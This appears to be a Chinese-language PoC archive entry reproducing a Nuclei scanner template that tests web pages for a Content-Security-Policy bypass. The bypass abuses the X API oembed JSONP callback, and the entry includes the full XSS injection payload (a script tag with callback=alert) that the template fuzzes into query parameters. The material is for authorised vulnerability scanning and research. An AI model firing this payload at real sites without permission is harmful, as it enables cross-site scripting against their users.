---
title: 'x-api-csp-bypass: Content-Security-Policy Bypass - X API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: x-api
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/x-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/zpxi8tehEoePJgaOD9RwX5QZ7JSlXE7YjN1Ho9Fkcnf_9xGtUvJjJnhcGtY_qR5XIY-HCO1eu-OPtACr_fQyc-cVgiMnckQ_B7QW6c8
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
---

# x-api-csp-bypass: Content-Security-Policy Bypass - X API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zpxi8tehEoePJgaOD9RwX5QZ7JSlXE7YjN1Ho9Fkcnf_9xGtUvJjJnhcGtY_qR5XIY-HCO1eu-OPtACr_fQyc-cVgiMnckQ_B7QW6c8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：x-api
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: x-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - X API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,x-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "x.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: x_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.x.com/1/statuses/oembed.json?url=https:%2F%2Ftwitter.com%2FMartina%2Fstatus%2F867710263654580226&callback=alert&_=1496363308445"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "x_api_csp_xss == true"
# digest: 4a0a004730450220327f2bc7c35141f8fb83a5010a6682f0c13d30c22455bb4291e1f9abf5cccd36022100874289c217c88a4e4f0c3894ca8f253d6be916276e0086e8d003e3593c82d949:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_x-api-csp-bypass-content-security-policy-bypass-x-api.yaml`](../../pocs/2025/2025_x-api-csp-bypass-content-security-policy-bypass-x-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/x-api-csp-bypass.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/xss/csp-bypass
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/ibm-api-csp-bypass.yaml
